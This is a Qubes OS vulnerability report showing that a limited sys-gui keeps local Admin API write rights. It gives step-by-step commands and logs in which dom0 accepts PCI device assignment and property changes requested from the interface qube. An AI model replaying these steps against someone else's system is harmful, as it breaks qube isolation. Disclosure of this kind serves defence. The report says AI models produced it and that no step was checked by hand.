### Qubes OS release

R4.3.2 (qubes-mgmt-salt-dom0-virtual-machines 4.3.19-1.fc41). main has the same lines.

### Brief summary

An attacker who controls a limited sys-gui can assign dom0's PCI devices to the qubes it displays and change their settings through the Admin API. In #11323, limited means the interface qube's pillar omits `admin-global-permissions`. The shipped pillar sets `rwx`, which gives full control by design. This affects users who enabled sys-gui or its GPU or VNC variant and removed the key. Shown with the stock packages: dom0 accepted the assignment and saved it in `qubes.xml`. It also accepted it with `ro`.

Unlike #11416, this happens on a new limited setup. QubesOS/qubes-mgmt-salt-dom0-virtual-machines#102 fixes only the global lines.

### Steps to reproduce

1. In dom0, apply the policy part of the formula for a test interface qube named `test-gui`, with no pillar for it:
   ```
   sudo tee /srv/salt/test_gui.sls > /dev/null <<'EOF'
   {% from "qvm/template-gui.jinja" import gui_common -%}
   {{ gui_common('test-gui') }}
   EOF
   sudo qubesctl --dom0-only state.sls test_gui
   ```
2. Create `test-gui` and an app qube it displays, then start `test-gui`:
   ```
   qvm-create --class AppVM --template fedora-44-xfce --label black --prop netvm= --prop guivm= --prop memory=600 --prop maxmem=0 --prop qrexec_timeout=300 test-gui
   qvm-create --class AppVM --template fedora-44-xfce --label blue --prop netvm= --prop guivm=test-gui work
   qvm-start test-gui
   ```
3. In dom0, write a request that assigns one of dom0's PCI devices to `work`, and copy it into `test-gui`.
   ```
   python3 -c "import qubesadmin; from qubesadmin.device_protocol import DeviceAssignment; app = qubesadmin.Qubes(); dev = app.domains['dom0'].devices['pci']['00_14.2']; open('/tmp/assign-work', 'wb').write(DeviceAssignment(dev, frontend_domain=app.domains['work'], mode='required', options={'permissive': 'True', 'no-strict-reset': 'True'}).serialize())"
   qvm-run -p --no-gui test-gui 'cat > /tmp/assign-work' < /tmp/assign-work
   ```
4. Send the request from `test-gui`, then look for the device in `qubes.xml`:
   ```
   qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | od -c | head -3
   grep -n -C 1 '00_14.2' /var/lib/qubes/qubes.xml
   ```

### Expected behavior

dom0 refuses the call (`Request refused`). According to #11323, a limited interface qube "should get only permissions necessary to use the system (but not modify its configuration, including devices)".

### Actual behavior

dom0 accepts the call (answer `0`) and saves both options with the assignment in `qubes.xml`. Assigning the device to `test-gui` itself works the same way. The interface qube can also change settings such as the label of `work`. dom0 refuses the calls that create a qube or act on a qube that `test-gui` doesn't display. `work` was never started, so no device was passed through.

### Additional information

- Cause: the formula adds the interface qube to `include/admin-local-rwx` for itself and the qubes it displays, in every mode ([template-gui.jinja, lines 55-61](https://github.com/QubesOS/qubes-mgmt-salt-dom0-virtual-machines/blob/e0836d5424d984fa4e3ba69509889efd44bb7dfe/qvm/template-gui.jinja#L55-L61)). The key selects only the global lines. Device calls check policy only for the receiving qube (#11323).
- Which local operations should a limited interface qube keep? In a control run, moving the two lines by hand to `admin-local-ro` refused the assignment and the property change, but also `admin.vm.Shutdown`. No GUI session ran with that change, and the next run of the formula would append the lines again.
- Should `ro`, the other option on the [GUI domain page](https://doc.qubes-os.org/en/latest/user/advanced-topics/gui-domain.html), limit the local rights in the same way?

<details><summary><strong>Testing and verification</strong></summary>

The steps ran on bare-metal Qubes OS 4.3.2 with stock packages including qubes-core-dom0 4.3.53 and qubes-core-qrexec-dom0 4.3.15. One run covered the unset key, `ro` and the control. The excerpts use `test-gui` and `work` instead of the original qube names.

`test-gui` is an app qube that holds the policy of the formula, not a sys-gui built by it. The in-qube part of the formula and a GUI session weren't run, and the GPU and VNC variants weren't set up. They use the same macro. Attaching the device to a running qube wasn't run either, but the policy engine allows it. The full log, the script and the answers of the policy engine are on the [proof page](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/8ad86e9aa4461d3f788b97915a9934708b45d560/proofs/QubesOS__qubes-mgmt-salt-dom0-virtual-machines__limited-gui-admin-local-rwx/README.md).

</details>

<details><summary>Without the key, then with ro</summary>

Without `admin-global-permissions`:

```
$ grep -n 'test-gui' /etc/qubes/policy.d/include/admin-local-rwx /etc/qubes/policy.d/include/admin-local-ro /etc/qubes/policy.d/include/admin-global-rwx /etc/qubes/policy.d/include/admin-global-ro || true
/etc/qubes/policy.d/include/admin-local-rwx:11:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-local-rwx:12:test-gui test-gui allow target=dom0

$ echo -n 'name=test-x label=red' | qvm-run -p --no-gui test-gui 'qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm default-dvm admin.vm.device.pci.Assigned' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | od -c | head -3; echo "rc=${PIPESTATUS[0]}"
0000000   0  \0
0000002
rc=0

$ python3 -c "import qubesadmin; vm=qubesadmin.Qubes().domains['work']; print('work assigned:', [(str(a.backend_domain), a.port_id, a.mode.value, a.options) for a in vm.devices['pci'].get_assigned_devices()])"
work assigned: [('dom0', '00_14.2', 'required', {'permissive': 'True', 'no-strict-reset': 'True'})]

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm test-gui admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-self' | od -c | head -3; echo "rc=${PIPESTATUS[0]}"
0000000   0  \0
0000002
rc=0

$ grep -n -C 1 '00_14.2' /var/lib/qubes/qubes.xml | head -12
185-      <devices class="pci">
186:        <device backend-domain="dom0" id="00_14.2" mode="required" identity="0x8086:0x43ef::p050000"/>
187-      </devices>
--
216-      <devices class="pci">
217:        <device backend-domain="dom0" id="00_14.2" mode="required" identity="0x8086:0x43ef::p050000">
218-          <option name="permissive">True</option>

$ echo -n hvm | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+virt_mode' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"; qvm-prefs work virt_mode
0 rc=0
hvm

$ echo -n green | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+label' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"; qvm-prefs work label
0 rc=0
green
```

With `admin-global-permissions: 'ro'`:

```
$ grep -n 'test-gui' /etc/qubes/policy.d/include/admin-local-rwx /etc/qubes/policy.d/include/admin-local-ro /etc/qubes/policy.d/include/admin-global-rwx /etc/qubes/policy.d/include/admin-global-ro || true
/etc/qubes/policy.d/include/admin-local-rwx:11:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-local-rwx:12:test-gui test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-global-ro:14:test-gui @adminvm allow target=dom0
/etc/qubes/policy.d/include/admin-global-ro:15:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-global-ro:16:test-gui test-gui allow target=dom0

$ echo -n 'name=test-x label=red' | qvm-run -p --no-gui test-gui 'qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | od -c | head -3; echo "rc=${PIPESTATUS[0]}"
0000000   0  \0
0000002
rc=0
```

</details>

<details><summary>Control: the two lines in admin-local-ro</summary>

```
$ grep -n 'test-gui' /etc/qubes/policy.d/include/admin-local-rwx /etc/qubes/policy.d/include/admin-local-ro /etc/qubes/policy.d/include/admin-global-rwx /etc/qubes/policy.d/include/admin-global-ro || true
/etc/qubes/policy.d/include/admin-local-ro:14:test-gui @tag:guivm-test-gui allow target=dom0
/etc/qubes/policy.d/include/admin-local-ro:15:test-gui test-gui allow target=dom0

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.device.pci.Assign+dom0+00_14.2 < /tmp/assign-work' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126

$ echo -n blue | qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Set+label' | tr '\0' ' '; echo "rc=${PIPESTATUS[1]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.Shutdown' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
Request refused
rc=126

$ qvm-run -p --no-gui test-gui 'qrexec-client-vm work admin.vm.property.Get+label' | tr '\0' ' '; echo "rc=${PIPESTATUS[0]}"
0 default=False type=label greenrc=0
```

</details>

Written with AI assistance: Claude Opus 5.5 found the bug, ran the steps and wrote this text, Gemini 4 Neon reproduced it and rated its priority, and GPT 6.3 Astra reviewed the text, with no step checked by hand.
